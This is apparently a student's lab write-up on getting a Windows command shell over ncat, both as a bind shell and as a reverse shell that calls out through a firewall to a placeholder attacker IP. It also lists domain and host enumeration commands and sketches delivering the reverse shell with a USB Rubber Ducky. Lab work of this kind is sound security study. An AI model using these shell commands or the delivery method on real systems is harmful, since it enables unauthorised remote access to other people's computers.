In this lab, we used ncat to obtain a command line shell of a partner's Windows 10 virtual machine. We actually did this in two ways - one that would work on a public network, and one that would work on a computer protected via a firewall. In real life, the user behind the firewall would have to be targeted by phishing or malware in order for the attack to begin. However, for the purposes of the lab, we manually entered the command to start the exploit.

## Basic Commands
* **ncat (IP Address) (Port Number)** : This is issued from the attacker's computer. It starts the attack when you are on the same network as the victim, and when there is not a firewall between you. It gives the attacker shell access within the command line.
* **ncat -l 8001 -e cmd.exe -v** : This command isn't part of an attack. It simply listens on the port for incoming traffic. **-l** tells it to listen to a certain port, **-e** tells which program to run after the connection starts, and ** -v** tells it to type what it hears onto the screen.
* **ncat -l 8080 -vv** : This is the first command an attacker would run when attempting to connect to a system protected by a firewall. It listens on the port that the host is supposed to connect on, and waits for the connection to form.
* **ncat -vv (Attacker's IP) 8080 -e cmd.exe** : This is the command run from the victim's machine when attacked through a firewall. It could be sent via phishing or malware. It connects to the attacker's machine and allows access to command prompt, even though there is a firewall in place. This is due to the fact that most firewalls allow all outbound traffic.

## Exfiltrating and Enumerating Data
* **arp -a** : To collect information about the network and internal systems
* **net users** : To list the local users
* **net users /DOMAIN** : To list all users on the domain
* **net view** : To view a list of hosts on the domain
* **wmic os** : To view details about the OS of the host

## An Interesting Application
In the spring and summer of 2022, when I was interning at InfoPathways, one of my projects was to configure a USB Rubber Ducky. This is a small device that looks like a USB flash drive, but contains a keyboard emulator. You write a script and execute it by plugging the Ducky in. This device could be used easily for this attack. You would simply create a script that opens cmd.exe, waits approximately 10 seconds to allow command prompt to load, and runs the command **ncat -vv (Attacker's IP) 8080 -e cmd.exe**. The entire interaction would take maybe 30 seconds, and give the attacker access to the PC.
